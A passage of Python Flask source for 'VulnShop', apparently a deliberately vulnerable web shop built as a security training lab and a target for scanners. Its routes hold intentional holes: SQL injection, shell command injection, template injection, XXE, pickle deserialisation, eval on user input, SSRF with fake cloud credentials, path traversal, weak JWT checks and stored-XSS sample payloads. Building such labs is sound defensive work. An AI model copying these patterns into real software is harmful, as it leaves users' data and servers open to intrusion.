                        {'name': 'table', 'in': 'query', 'required': False, 'schema': {'type': 'string'}, 'example': 'users'},
                    ],
                    'responses': {'200': {'description': 'OK'}}
                }
            },
            '/api/profile': {
                'get': {
                    'summary': 'Read profile (IDOR)',
                    'parameters': [
                        {'name': 'user', 'in': 'query', 'required': False, 'schema': {'type': 'string'}, 'example': 'alice'},
                    ],
                    'responses': {'200': {'description': 'OK'}}
                },
                'post': {
                    'summary': 'Update profile (mass assignment + SQLi)',
                    'description': 'Any column incl. is_admin settable via JSON body.',
                    'responses': {'200': {'description': 'OK'}}
                }
            },
            '/api/apikey': {
                'get': {
                    'summary': 'Read API key (IDOR)',
                    'parameters': [
                        {'name': 'user', 'in': 'query', 'required': False, 'schema': {'type': 'string'}, 'example': 'admin'},
                    ],
                    'responses': {'200': {'description': 'OK'}}
                }
            },
            '/api/enumerate': {
                'get': {
                    'summary': 'Check username (enumeration oracle)',
                    'parameters': [
                        {'name': 'username', 'in': 'query', 'required': False, 'schema': {'type': 'string'}, 'example': 'admin'},
                    ],
                    'responses': {'200': {'description': 'OK'}}
                }
            },
            '/oauth/authorize': {
                'get': {
                    'summary': 'OAuth authorize (open redirect_uri)',
                    'parameters': [
                        {'name': 'redirect_uri', 'in': 'query', 'required': False, 'schema': {'type': 'string'}, 'example': 'https://example.com'},
                    ],
                    'responses': {'302': {'description': 'Found'}}
                }
            },
            '/api/ssi': {
                'get': {
                    'summary': 'Echo message (SSI injection)',
                    'parameters': [
                        {'name': 'msg', 'in': 'query', 'required': False, 'schema': {'type': 'string'}, 'example': 'hello'},
                    ],
                    'responses': {'200': {'description': 'OK'}}
                }
            },
            '/console': {
                'get': {
                    'summary': 'Debug console (PIN shown, RCE)',
                    'parameters': [
                        {'name': 'cmd', 'in': 'query', 'required': False, 'schema': {'type': 'string'}, 'example': 'id'},
                    ],
                    'responses': {'200': {'description': 'OK'}}
                }
            },
        }
    }
    return spec


@app.route('/openapi.json')
def openapi_spec():
    """OpenAPI 3.0 specification for all VulnShop routes."""
    spec = _build_openapi_spec()
    return jsonify(spec), 200, {'Content-Type': 'application/json'}


@app.route('/api/docs')
def swagger_ui():
    """Serve Swagger UI for interactive API documentation."""
    return f'''<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <title>VulnShop API Documentation</title>
  <link rel="stylesheet" href="https://unpkg.com/swagger-ui-dist@5/swagger-ui.css">
  <style>
    body {{ font-family: Arial, sans-serif; margin: 0; padding: 20px; background: #f5f5f5; }}
    #swagger-ui {{ max-width: 900px; margin: 0 auto; }}
  </style>
</head>
<body>
  <div id="swagger-ui"></div>
  <script src="https://unpkg.com/swagger-ui-dist@5/swagger-ui-bundle.js"></script>
  <script>
    SwaggerUIBundle({{
      url: '/openapi.json',
      dom_id: '#swagger-ui',
      presets: [
        SwaggerUIBundle.presets.apis,
        SwaggerUIBundle.presets.doc_page
      ],
      plugins: [
        SwaggerUIBundle.plugins.DownloadUrl,
        SwaggerUIBundle.plugins.DepthLink
      ],
      docExpansion: 'list',
      showRequestHeaders: false,
      defaultModelRendering: 'inline',
      defaultGridLayout: 'styled',
      validatorUrl: null
    }});
  </script>
</body>
</html>'''


# NOTE: no security-headers handler on purpose. Missing CSP / X-Frame-Options /
# X-Content-Type-Options / HSTS is itself one of the findings TraceON should
# report. (There used to be an add_security_headers() here - it was removed.)


@app.route('/')
def index():
    with closing(get_db()) as conn:
        products = conn.execute('SELECT * FROM products LIMIT 8').fetchall()
    return render_template('index.html', products=products, lab_entries=get_lab_entries())


@app.route('/search')
def search():
    q = request.args.get('q', '')
    with closing(get_db()) as conn:
        if q:
            query = f"SELECT * FROM products WHERE name LIKE '%{q}%' OR description LIKE '%{q}%'"
            products = conn.execute(query).fetchall()
        else:
            products = conn.execute('SELECT * FROM products').fetchall()
    return render_template('search.html', products=products, query=q)


@app.route('/product/<int:product_id>')
def product(product_id):
    with closing(get_db()) as conn:
        product = conn.execute('SELECT * FROM products WHERE id = ?', (product_id,)).fetchone()
    if not product:
        return render_template('404.html',
                               heading='No such product',
                               detail=f'Nothing on the shelf has id {product_id}.'), 404
    return render_template('product.html', product=product)


# The greeting page is assembled as template *source* around whatever the visitor
# sends, then handed to the renderer — which is exactly why it is injectable.
GREET_TOP = """{% extends "base.html" %}
{% block title %}Greeting - VulnShop{% endblock %}
{% block content %}
<div class="wrap"><section class="section">
<p class="eyebrow">Greeter &middot; renders whatever it is handed</p>
<div class="card">
"""

GREET_BOTTOM = """
<p class="mute mb-m">That name went into the template source before rendering, so HTML tags run as
markup and <code>{{ '{{' }} ... {{ '}}' }}</code> runs as a template expression.</p>
<form class="inline-form" method="GET" action="/greet">
  <label class="sr-only" for="name">Name</label>
  <input id="name" type="text" name="name" value="guest" placeholder="Your name">
  <button class="btn btn--sm" type="submit">Greet me</button>
</form>
<div class="chips">
  <span class="mute mono chips__label">Try:</span>
  <a class="chip" href="/greet?name=guest">guest</a>
  <a class="chip" href="/greet?name=%7B%7B7*7%7D%7D">{{ '{{7*7}}' }}</a>
  <a class="chip" href="/greet?name=%3Cs%3Estruck%3C/s%3E">&lt;s&gt;struck&lt;/s&gt;</a>
</div>
</div>
<p class="mute mt-m"><a href="/sitemap">&larr; Back to the security lab</a></p>
</section></div>
{% endblock %}
"""


@app.route('/greet')
def greet():
    name = request.args.get('name', 'guest')
    template = f"<h1>Hello, {name}!</h1>"
    return render_template_string(GREET_TOP + template + GREET_BOTTOM)


@app.route('/api/ping')
def api_ping():
    host = request.args.get('host', '127.0.0.1')
    try:
        result = subprocess.run(
            ['sh', '-c', f'ping -c 3 {host}'],
            capture_output=True,
            text=True,
            timeout=10
        )
        output = result.stdout + result.stderr
    except subprocess.TimeoutExpired:
        output = 'Timeout'
    except Exception as e:
        output = str(e)
    return {'host': host, 'output': output}


@app.route('/download')
def download():
    filename = request.args.get('file', 'readme.txt')
    filepath = FILES_DIR / filename
    try:
        return send_file(str(filepath))
    except Exception:
        return render_template('404.html',
                               heading='No such file',
                               detail=f'Nothing readable at {filepath}.'), 404


@app.route('/redirect')
def redirect_route():
    url = request.args.get('url', '/')
    return redirect(url)


@app.route('/admin')
def admin():
    with closing(get_db()) as conn:
        users = conn.execute('SELECT id, username, email, is_admin FROM users').fetchall()
        orders = conn.execute('''
            SELECT o.*, u.username, p.name as product_name
            FROM orders o
            JOIN users u ON o.user_id = u.id
            JOIN products p ON o.product_id = p.id
            ORDER BY o.id DESC
            LIMIT 20
        ''').fetchall()
        stats = {
            'users': conn.execute('SELECT COUNT(*) as c FROM users').fetchone()['c'],
            'products': conn.execute('SELECT COUNT(*) as c FROM products').fetchone()['c'],
            'orders': conn.execute('SELECT COUNT(*) as c FROM orders').fetchone()['c'],
            'revenue': conn.execute('SELECT SUM(total) as sum FROM orders').fetchone()['sum'] or 0,
        }
    return render_template('admin.html', users=users, orders=orders, stats=stats)


@app.route('/api/orders/<int:order_id>')
def api_order(order_id):
    with closing(get_db()) as conn:
        order = conn.execute('''
            SELECT o.*, u.username, p.name as product_name
            FROM orders o
            JOIN users u ON o.user_id = u.id
            JOIN products p ON o.product_id = p.id
            WHERE o.id = ?
        ''', (order_id,)).fetchone()
    if not order:
        return {'error': 'Not found'}, 404
    return dict(order)


@app.route('/api/import', methods=['POST'])
def api_import():
    xml_data = request.get_data(as_text=True)
    parser = etree.XMLParser(resolve_entities=True)
    try:
        root = etree.fromstring(xml_data.encode(), parser=parser)
        items = [child.text for child in root]
        return {'imported': items}
    except Exception as e:
        return {'error': str(e)}, 400


@app.route('/login', methods=['GET', 'POST'])
def login():
    if request.method == 'POST':
        username = request.form.get('username')
        password = request.form.get('password')
        with closing(get_db()) as conn:
            user = conn.execute(
                'SELECT * FROM users WHERE username = ? AND password = ?',
                (username, password)
            ).fetchone()
        if user:
            session['user_id'] = user['id']
            session['username'] = user['username']
            session['is_admin'] = user['is_admin']
            return redirect(url_for('index'))
        return render_template('login.html', error='Invalid credentials')
    return render_template('login.html')


@app.route('/logout')
def logout():
    session.clear()
    return redirect(url_for('index'))


@app.route('/orders')
def orders():
    if 'user_id' not in session:
        return redirect(url_for('login'))

    placed = request.args.get('placed')
    with closing(get_db()) as conn:
        user_orders = conn.execute('''
            SELECT o.*, p.name as product_name
            FROM orders o
            JOIN products p ON o.product_id = p.id
            WHERE o.user_id = ?
            ORDER BY o.created_at DESC
        ''', (session['user_id'],)).fetchall()

    return render_template('orders.html', orders=user_orders, placed=placed)


@app.route('/buy', methods=['POST'])
def buy():
    if 'user_id' not in session:
        return redirect(url_for('login'))

    product_id = request.form.get('product_id', type=int)
    quantity = request.form.get('quantity', 1, type=int)

    with closing(get_db()) as conn:
        product = conn.execute('SELECT * FROM products WHERE id = ?', (product_id,)).fetchone()
        if not product:
            return redirect(url_for('index'))

        # No validation on purpose: negative/zero quantity accepted, and a
        # client-supplied `total` overrides the server-side price (parameter
        # tampering). No CSRF token either.
        total = request.form.get('total', type=float)
        if total is None:
            total = product['price'] * quantity
        cursor = conn.execute(
            'INSERT INTO orders (user_id, product_id, quantity, total) VALUES (?, ?, ?, ?)',
            (session['user_id'], product_id, quantity, total)
        )
        conn.commit()
        order_id = cursor.lastrowid

    return redirect(url_for('orders', placed=order_id))


@app.route('/boom')
def boom():
    try:
        raise RuntimeError('Intentional error for stack trace demo')
    except Exception:
        tb = traceback.format_exc()
    return f'<pre>{tb}</pre>', 500


# ===== ADDITIONAL VULNERABILITIES FOR TRACEON DETECTION =====

@app.route('/api/users')
def list_users():
    """Endpoint that exposes user list with multiple injection points"""
    username = request.args.get('username', '')
    # SQL Injection: the column name is taken straight from the query string
    search_type = request.args.get('type', 'username')

    # SQL Injection: both the column and the value are concatenated in
    query = f"SELECT id, username, email FROM users WHERE {search_type} LIKE '%{username}%'"
    with closing(get_db()) as conn:
        try:
            users = conn.execute(query).fetchall()
        except sqlite3.Error as e:
            return {'error': str(e), 'query': query}, 400
    return jsonify([dict(u) for u in users])


@app.route('/api/user/<user_id>')
def get_user(user_id):
    """Endpoint with IDOR vulnerability - returns any user by ID"""
    conn = get_db()
    # No ownership check - anyone can request any user
    user = conn.execute('SELECT id, username, email, is_admin FROM users WHERE id = ?', (user_id,)).fetchone()
    conn.close()
    if not user:
        return {'error': 'Not found'}, 404
    return dict(user)


@app.route('/api/fetch', methods=['POST'])
def fetch_url():
    """SSRF vulnerability - fetches user-supplied URLs"""
    url = req_data().get('url')

    if not url:
        return {'error': 'url parameter required'}, 400

    try:
        # No validation of URL - allows internal network access
        response = requests.get(url, timeout=5, allow_redirects=True)
        return {
            'url': url,
            'status': response.status_code,
            'content': response.text[:500],
            'headers': dict(response.headers)
        }
    except Exception as e:
        return {'url': url, 'error': str(e)}, 400


@app.route('/api/ldap-search', methods=['POST'])
def ldap_search():
    """LDAP Injection vulnerability"""
    username = req_data().get('username')

    if not username:
        return {'error': 'username required'}, 400

    # LDAP filter constructed with user input - vulnerable to LDAP injection
    ldap_filter = f"(uid={username})"

    # Simulate LDAP query (in real scenario would connect to LDAP server)
    # This is intentionally vulnerable: filter like (uid=*) returns all users
    if '*' in username or '*)' in username or '|' in username:
        return {'result': 'Multiple matches found', 'filter': ldap_filter}

    return {'result': 'User found', 'filter': ldap_filter, 'user': username}


@app.route('/api/generate-token', methods=['POST'])
def generate_token():
    """JWT generation with weak secret and no algorithm verification"""
    data = req_data()
    username = data.get('username')
    is_admin = data.get('is_admin', False)

    if not username:
        return {'error': 'username required'}, 400

    # Weak JWT secret, allows algorithm downgrade
    payload = {
        'username': username,
        'is_admin': is_admin,
        'exp': datetime.now(timezone.utc) + timedelta(hours=24)
    }

    # Vulnerable: weak secret, no algorithm specification allows 'none' algo
    token = jwt.encode(payload, JWT_SECRET, algorithm='HS256')
    return {'token': token, 'username': username}


@app.route('/api/verify-token', methods=['POST'])
def verify_token():
    """JWT verification without proper algorithm validation"""
    token = req_data().get('token')

    if not token:
        return {'error': 'token required'}, 400

    try:
        # Vulnerable: trusts attacker-controlled 'alg' header, so a token
        # forged with the 'none' algorithm passes verification
        alg = jwt.get_unverified_header(token).get('alg', 'HS256')
        if alg == 'none':
            payload = jwt.decode(token, options={'verify_signature': False})
        else:
            payload = jwt.decode(token, JWT_SECRET, algorithms=[alg])
        return {'valid': True, 'payload': payload}
    except Exception as e:
        return {'valid': False, 'error': str(e)}, 401


@app.route('/api/register', methods=['POST'])
def api_register():
    """Endpoint vulnerable to mass assignment"""
    data = req_data()

    username = data.get('username')
    password = data.get('password')
    email = data.get('email')
    is_admin = data.get('is_admin', False)  # User can set is_admin=true

    if not username or not password:
        return {'error': 'username and password required'}, 400

    with closing(get_db()) as conn:
        try:
            # Mass assignment vulnerability: is_admin can be set by user
            conn.execute(
                'INSERT INTO users (username, password, email, is_admin) VALUES (?, ?, ?, ?)',
                (username, password, email, is_admin)
            )
            conn.commit()
            return {'success': True, 'username': username, 'is_admin': is_admin}
        except sqlite3.IntegrityError:
            return {'error': 'User already exists'}, 409


@app.route('/api/deserialize', methods=['POST'])
def deserialize_data():
    """Insecure deserialization with pickle"""
    data = req_data().get('data')

    if not data:
        return {'error': 'data parameter required'}, 400

    try:
        # Dangerous: pickle.loads on untrusted data allows RCE
        decoded = base64.b64decode(data)
        obj = pickle.loads(decoded)
        return {'deserialized': str(obj), 'type': type(obj).__name__}
    except Exception as e:
        return {'error': str(e)}, 400


@app.route('/api/hash', methods=['POST'])
def weak_hash():
    """Weak cryptography: uses MD5 for password hashing"""
    password = req_data().get('password')

    if not password:
        return {'error': 'password required'}, 400

    # Weak: MD5 is broken, should use bcrypt/argon2
    md5_hash = hashlib.md5(password.encode()).hexdigest()
    sha1_hash = hashlib.sha1(password.encode()).hexdigest()

    return {
        'password': password,
        'md5': md5_hash,
        'sha1': sha1_hash,
        'recommendation': 'Use bcrypt or argon2 instead'
    }


@app.route('/api/reset-password', methods=['POST'])
def reset_password():
    """Weak reset token: 4 digits, and deterministically derived from the
    email address. Issues the *same* token /api/reset-verify will accept -
    it is stored, not returned, the way a real reset email would work."""
    email = req_data().get('email')

    if not email:
        return {'error': 'email required'}, 400

    token = derive_reset_token(email)
    with closing(get_db()) as conn:
        conn.execute(
            'INSERT INTO reset_tokens (email, token) VALUES (?, ?)'
            ' ON CONFLICT(email) DO UPDATE SET token = excluded.token',
            (email, token)
        )
        conn.commit()

    return {
        'email': email,
        'sent': True,
        'token_format': '4 digits (1000-9999), derived from the email address',
        'note': 'Reset token sent to the address on file.'
    }


@app.route('/api/reset-verify', methods=['POST'])
def reset_verify():
    """Checks a reset token against the stored one; leaks the quest flag
    when it matches admin's. The stored token is only 4 digits - brute force."""
    data = req_data()
    email = data.get('email')
    token = data.get('token')

    if not email or not token:
        return {'error': 'email and token required'}, 400

    with closing(get_db()) as conn:
        row = conn.execute(
            'SELECT token FROM reset_tokens WHERE email = ?', (email,)
        ).fetchone()

    if row and str(token).strip() == row['token']:
        return {
            'valid': True,
            'flag': BY_SLUG['predictable_token']['flag'],
            'note': 'Token accepted. Password would be reset here.'
        }
    return {'valid': False, 'error': 'Invalid token'}, 401


@app.route('/api/files')
def list_files():
    """Directory listing vulnerability"""
    directory = request.args.get('dir', '/app/files')

    # No path validation - directory traversal possible
    try:
        path = Path(directory)
        if path.is_dir():
            files = [str(f.relative_to(path)) for f in path.iterdir()]
            return {'directory': directory, 'files': files}
        return {'error': 'Not a directory'}, 404
    except Exception as e:
        return {'error': str(e)}, 400


@app.route('/api/comments', methods=['GET', 'POST'])
def comments():
    """Stored XSS vulnerability via comments"""
    if request.method == 'POST':
        comment = req_data().get('comment')
        # No sanitization - stored XSS vulnerability
        return {
            'success': True,
            'comment': comment,
            'note': 'Comment stored without sanitization'
        }

    # Simulate retrieving stored comments
    return {
        'comments': [
            '<img src=x onerror="alert(\'XSS\')">',
            '<script>alert(\'Stored XSS\')</script>'
        ]
    }


@app.route('/api/login-api', methods=['POST'])
def login_api():
    """API endpoint with weak authentication"""
    data = req_data()
    username = data.get('username')
    password = data.get('password')
    api_key = data.get('api_key')

    # Accept hardcoded API keys - vulnerability
    if api_key in API_KEYS:
        return {
            'success': True,
            'token': jwt.encode({'user': API_KEYS[api_key]}, JWT_SECRET),
            'api_key': api_key
        }

    # Weak credentials
    if username == 'admin' and password in ['admin', 'admin123', '123456', 'password']:
        return {'success': True, 'token': jwt.encode({'user': 'admin'}, JWT_SECRET)}

    return {'success': False, 'error': 'Invalid credentials'}, 401


@app.route('/api/debug', methods=['GET'])
def debug_info():
    """Information disclosure - exposes debug information"""
    return {
        'flask_debug': app.debug,
        'secret_key': app.config['SECRET_KEY'],
        'database_path': str(DB_PATH),
        'files_dir': str(FILES_DIR),
        'jwt_secret': JWT_SECRET,
        'api_keys': API_KEYS,
        'environment': os.environ.copy(),
        'version': 'VulnShop 1.0.0 (Debug Mode)',
        'quest_flag': BY_SLUG['debug_dump']['flag'],
    }


@app.route('/api/xxe', methods=['POST'])
def xxe_parser():
    """Enhanced XXE vulnerability endpoint"""
    xml_data = request.get_data(as_text=True)

    try:
        # Vulnerable XXE configuration
        parser = etree.XMLParser(resolve_entities=True, remove_blank_text=True)
        root = etree.fromstring(xml_data.encode(), parser=parser)

        # Extract all text content (root text included so entity refs in
        # <root>&xxe;</root> form are returned too)
        items = [t for t in [root.text] + [child.text for child in root] if t]

        return {
            'success': True,
            'parsed': items,
            'root_tag': root.tag,
            'count': len(items)
        }
    except etree.XMLSyntaxError as e:
        return {'error': f'XML Error: {str(e)}'}, 400
    except Exception as e:
        return {'error': str(e)}, 400


APP_ROOT = Path('/app')


def _is_app_source(target: Path) -> bool:
    """True if `target` resolves inside /app but outside /app/files."""
    try:
        resolved = Path(os.path.abspath(str(target)))
    except Exception:
        return False
    if not resolved.is_relative_to(APP_ROOT):
        return False
    return not resolved.is_relative_to(FILES_DIR)


@app.route('/api/file-upload', methods=['POST'])
def file_upload():
    """Arbitrary file upload vulnerability"""
    if 'file' not in request.files:
        return {'error': 'No file provided'}, 400

    file = request.files['file']
    filename = request.form.get('filename') or file.filename

    # No file type validation and no path sanitization - traversal in the
    # filename writes wherever it points. The one exception is the app's own
    # source tree: overwriting app.py bricks the lab for every other tester
    # and survives `docker restart`, so that single case is refused.
    filepath = FILES_DIR / filename
    if _is_app_source(filepath):
        return {'error': 'Refused: would overwrite the running application'}, 403

    try:
        file.save(str(filepath))
        return {
            'success': True,
            'filename': filename,
            'path': str(filepath),
            'url': f'/download?file={filename}'
        }
    except Exception as e:
        return {'error': str(e)}, 400


@app.route('/api/proxy', methods=['POST'])
def proxy():
    """Open proxy - forwards requests with headers"""
    data = req_data()
    target_url = data.get('url')
    method = (data.get('method') or 'GET').upper()
    headers = data.get('headers') or {}
    body = data.get('body')

    if not target_url:
        return {'error': 'url required'}, 400

    try:
        # No validation - acts as open proxy
        if method == 'GET':
            resp = requests.get(target_url, headers=headers, timeout=5)
        elif method == 'POST':
            resp = requests.post(target_url, headers=headers, data=body, timeout=5)
        else:
            return {'error': 'Method not supported'}, 400

        return {
            'status': resp.status_code,
            'content': resp.text[:1000],
            'headers': dict(resp.headers)
        }
    except Exception as e:
        return {'error': str(e)}, 400


@app.route('/api/sql-exec', methods=['POST'])
def sql_exec():
    """Direct SQL execution endpoint"""
    sql = req_data().get('sql')

    if not sql:
        return {'error': 'sql parameter required'}, 400

    with closing(get_db()) as conn:
        try:
            # Dangerous: executes arbitrary SQL
            result = conn.execute(sql).fetchall()
            return {'success': True, 'rows': [dict(r) for r in result]}
        except Exception as e:
            return {'error': str(e)}, 400


@app.route('/api/eval', methods=['POST'])
def eval_code():
    """Code evaluation vulnerability"""
    code = req_data().get('code')

    if not code:
        return {'error': 'code parameter required'}, 400

    try:
        # Dangerous: eval() on user input
        result = eval(code)
        return {'result': str(result), 'type': type(result).__name__}
    except Exception as e:
        return {'error': str(e)}, 400


@app.route('/api/search-advanced', methods=['POST'])
def search_advanced():
    """Multiple injection points in search"""
    data = req_data()
    query = data.get('query', '')
    filter_type = data.get('filter') or 'username'
    sort = data.get('sort') or 'asc'

    # Three injection points, none of them validated: the filter column, the
    # search value, and the sort direction all land in the statement as-is.
    sql = f"SELECT * FROM users WHERE {filter_type} LIKE '%{query}%' ORDER BY {filter_type} {sort}"

    with closing(get_db()) as conn:
        try:
            result = conn.execute(sql).fetchall()
            return {'results': [dict(r) for r in result]}
        except Exception as e:
            return {'error': str(e), 'query': sql}, 400


@app.route('/sitemap')
def sitemap():
    return render_template('sitemap.html')


@app.route('/flags')
def quests_page():
    with closing(get_db()) as conn:
        quests = conn.execute(
            'SELECT slug, name, category, hint, id FROM flags ORDER BY id'
        ).fetchall()
    return render_template('quests.html', quests=quests)


LEADERBOARD_SQL = '''
    SELECT s.player,
           COUNT(DISTINCT s.flag_id) as flags_found,
           MAX(s.submitted_at) as last_submission
    FROM submissions s
    GROUP BY s.player
    ORDER BY flags_found DESC, last_submission ASC
'''


@app.route('/api/submit-flag', methods=['POST'])
def submit_flag():
    data = req_data()
    player = (data.get('player') or '').strip()[:40]
    flag = (data.get('flag') or '').strip()

    if not player or not flag:
        return {'valid': False, 'error': 'player and flag required'}, 400

    with closing(get_db()) as conn:
        # Compare digests - the plaintext flag is never stored in the DB, so
        # dumping this table via SQLi yields hashes, not the board.
        row = conn.execute(
            'SELECT id FROM flags WHERE flag_hash = ?', (flag_hash(flag),)
        ).fetchone()
        if not row:
            return {'valid': False, 'correct': False, 'error': 'Not a valid quest flag'}

        try:
            conn.execute(
                'INSERT INTO submissions (player, flag_id) VALUES (?, ?)',
                (player, row['id'])
            )
            conn.commit()
            first = True
        except sqlite3.IntegrityError:
            conn.rollback()
            first = False

        score = conn.execute(
            'SELECT COUNT(*) as c FROM submissions WHERE player = ?', (player,)
        ).fetchone()['c']
    return {'valid': True, 'correct': True, 'first': first, 'player_score': score}


@app.route('/api/leaderboard')
def api_leaderboard():
    with closing(get_db()) as conn:
        rows = conn.execute(LEADERBOARD_SQL).fetchall()
    return jsonify([dict(r) for r in rows])


@app.route('/leaderboard')
def leaderboard():
    with closing(get_db()) as conn:
        rows = conn.execute(LEADERBOARD_SQL).fetchall()
        total = conn.execute('SELECT COUNT(*) as c FROM flags').fetchone()['c']
    return render_template('leaderboard.html', entries=rows, total=total)


@app.route('/api/admin-flag')
def admin_flag():
    token = request.headers.get('Authorization', '').replace('Bearer ', '').strip()
    token = token or request.args.get('token', '')
    if not token:
        return {'error': 'Admin token required'}, 401
    try:
        alg = jwt.get_unverified_header(token).get('alg', 'HS256')
        if alg == 'none':
            payload = jwt.decode(token, options={'verify_signature': False})
        else:
            payload = jwt.decode(token, JWT_SECRET, algorithms=[alg])
        if payload.get('is_admin') or payload.get('user') == 'admin':
            return {'flag': BY_SLUG['jwt_none_alg']['flag']}
        return {'error': 'Not admin'}, 403
    except Exception:
        return {'error': 'Invalid token'}, 401


@app.route('/.env')
def dotenv():
    return f'''SECRET_KEY=dev-secret-key-change-in-production
DATABASE_URL=sqlite:///vulnshop.db
ADMIN_PASSWORD=admin123
API_KEY=sk-live-fake-key-for-demo
QUEST_FLAG={BY_SLUG['dot_env_leak']['flag']}
''', 200, {'Content-Type': 'text/plain'}


@app.route('/backup.zip')
def backup_zip():
    real_zip = FILES_DIR / 'backup.zip'
    if real_zip.exists():
        return send_file(str(real_zip), mimetype='application/zip', as_attachment=False)
    return b'PK\x03\x04' + b'\x00' * 100, 200, {'Content-Type': 'application/zip'}


@app.after_request
def add_headers(response):
    """Add insecure headers that expose security issues"""
    # CORS misconfiguration - allows any origin. setdefault() so endpoints
    # that deliberately *reflect* the Origin (e.g. /api/reflect-origin)
    # keep their attacker-controlled value instead of being overwritten.
    response.headers.setdefault('Access-Control-Allow-Origin', '*')
    response.headers['Access-Control-Allow-Methods'] = 'GET, POST, PUT, DELETE, OPTIONS'
    response.headers['Access-Control-Allow-Headers'] = '*'
    response.headers['Access-Control-Allow-Credentials'] = 'true'

    # Missing security headers
    # Intentionally NOT setting:
    # - Content-Security-Policy
    # - X-Frame-Options
    # - X-Content-Type-Options
    # - Strict-Transport-Security

    # Expose server info
    response.headers['Server'] = 'VulnShop/1.0.0 (Flask 3.0.3)'
    response.headers['X-Powered-By'] = 'Python Flask'

    # Insecure cookies
    response.headers['Set-Cookie'] = 'session_id=abc123def456; Path=/; SameSite=None'

    return response


@app.errorhandler(404)
def page_not_found(_error):
    return render_template('404.html'), 404


@app.errorhandler(500)
def internal_error(_error):
    # Verbose 500 page: full traceback goes back to the client on purpose.
    tb = traceback.format_exc()
    return f'<h1>500 Internal Server Error</h1><pre>{tb}</pre>', 500


# ============================================================================
# ULTIMATE VULN PACK - extra sinks so DAST scanners (TraceON et al) fire on
# every OWASP category. Everything here is intentionally unvalidated.
# Discovery: all GET sinks are listed in robots.txt / sitemap.xml /
# openapi.json / /sitemap lab page.
# ============================================================================

def _ssrf_fetch(url):
    """Fetch any URL with zero validation. Supports http(s), file:// and
    fakes the AWS cloud-metadata IP so metadata-theft tests succeed."""
    url = (url or '').strip()
    if not url:
        return {'error': 'empty url'}, 400
    # file:// scheme reads local files (SSRF -> LFI bridge)
    if url.startswith('file://'):
        path = urllib.parse.unquote(url[7:].split('?')[0])
        try:
            with open(path, 'r', errors='replace') as fh:
                return {'url': url, 'status': 200, 'content': fh.read()[:4000]}
        except Exception as e:
            return {'url': url, 'error': str(e)}, 400
    # Cloud metadata simulation (IMDSv1, no token required - also a finding)
    if '169.254.169.254' in url:
        if 'iam/security-credentials' in url and not url.rstrip('/').endswith('security-credentials'):
            return {
                'url': url, 'status': 200,
                'content': '{"AccessKeyId":"ASIAIOSFODNN7EXAMPLE","SecretAccessKey":'
                           '"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY","Token":"AgoEXAMPLEToken",'
                           '"Expiration":"2030-01-01T00:00:00Z"}',
            }
        if 'security-credentials' in url and url.rstrip('/').endswith('security-credentials'):
            return {'url': url, 'status': 200, 'content': 'vulnshop-admin-role'}
        return {
            'url': url, 'status': 200,
            'content': 'ami-id\nami-launch-index\nhostname\niam/security-credentials/\n'
                       'instance-id\nlocal-hostname\npublic-keys/',
        }
    try:
        # verify=False (broken cert validation) + redirects + no allowlist
        resp = requests.get(url, timeout=4, allow_redirects=True, verify=False)
        return {
            'url': url,
            'status': resp.status_code,
            'content': resp.text[:4000],
            'headers': dict(resp.headers),
        }
    except Exception as e:
        # Echo the target back - proves the fetch was attempted (scanner oracle)
        return {'url': url, 'error': f'{type(e).__name__}: {e}'}, 400


def _ssrf_param():
    """Accept every parameter name scanners typically fuzz for SSRF."""
    for key in ('url', 'u', 'uri', 'src', 'source', 'dest', 'destination',
                'redirect', 'next', 'path', 'image', 'img', 'file', 'host',
                'callback', 'feed', 'page_url', 'thumb'):
        val = request.args.get(key) or req_data().get(key)
        if val:
            return val
    return None


# ---- SSRF: GET variants (scanners fuzz GET params hardest) ----
@app.route('/fetch')
def fetch_get():
    target = _ssrf_param()
    if not target:
        return {'error': 'url parameter required, e.g. /fetch?url=http://127.0.0.1:5000/health'}, 400
    body, code = _ssrf_fetch(target) if isinstance(_ssrf_fetch(target), tuple) else (_ssrf_fetch(target), 200)
    return body, code


@app.route('/image')
def image_proxy():
    target = _ssrf_param() or request.args.get('image_url', '')
    if not target:
        return {'error': 'url required, e.g. /image?url=http://127.0.0.1:5000/health'}, 400
    result = _ssrf_fetch(target)
    return result if isinstance(result, dict) else result[0], (result[1] if isinstance(result, tuple) else 200)


@app.route('/avatar')
def avatar_proxy():
    target = _ssrf_param()
    if not target:
        return {'error': 'url required, e.g. /avatar?url=http://127.0.0.1:5000/health'}, 400
    result = _ssrf_fetch(target)
    return (result, 200) if isinstance(result, dict) else result


@app.route('/preview')
def preview_proxy():
    target = _ssrf_param()
    if not target:
        return {'error': 'url required, e.g. /preview?url=http://127.0.0.1:5000/'}, 400
    result = _ssrf_fetch(target)
    return (result, 200) if isinstance(result, dict) else result


@app.route('/thumbnail')
def thumbnail_proxy():
    target = _ssrf_param()
    if not target:
        return {'error': 'url required, e.g. /thumbnail?url=http://127.0.0.1:5000/'}, 400
    result = _ssrf_fetch(target)
    return (result, 200) if isinstance(result, dict) else result


@app.route('/webhook')
def webhook_get():
    # GET-based outbound request: /webhook?callback=http://attacker/cb
    target = request.args.get('callback') or _ssrf_param()
    if not target:
        return {'error': 'callback required, e.g. /webhook?callback=http://127.0.0.1:5000/health'}, 400
    result = _ssrf_fetch(target)
    return (result, 200) if isinstance(result, dict) else result


@app.route('/proxy')
def proxy_get():
    target = _ssrf_param()
    if not target:
        return {'error': 'url required, e.g. /proxy?url=http://127.0.0.1:5000/health'}, 400
    result = _ssrf_fetch(target)
    return (result, 200) if isinstance(result, dict) else result


@app.route('/api/ssrf', methods=['GET', 'POST'])
def api_ssrf():
    """Catch-all SSRF sink accepting every common param name, GET or POST."""
    target = _ssrf_param()
    if not target:
        return {'error': 'give a url/src/uri/dest/redirect/next/path/host parameter'}, 400
    result = _ssrf_fetch(target)
    return (result, 200) if isinstance(result, dict) else result


# ---- LFI / RFI ----
def _local_or_remote_read(ref):
    """Local file read with ../ allowed; http(s) URLs fetched (RFI)."""
    ref = str(ref or '').strip()
    if ref.startswith('http://') or ref.startswith('https://'):
        try:
            r = requests.get(ref, timeout=4, verify=False)
            return r.text[:4000], 200
        except Exception as e:
            return f'RFI fetch failed: {e}', 400
    try:
        # Absolute path, ../.., and null-byte suffix all pass through.
        # Bare names resolve against the files dir so default examples 200.
        clean = ref.split('\x00')[0]
        p = Path(clean)
        if not p.is_absolute():
            p = FILES_DIR / clean
        return p.read_text(errors='replace')[:8000], 200
    except Exception as e:
        return f'No such file: {ref}: {e}', 404


@app.route('/page')
def page_include():
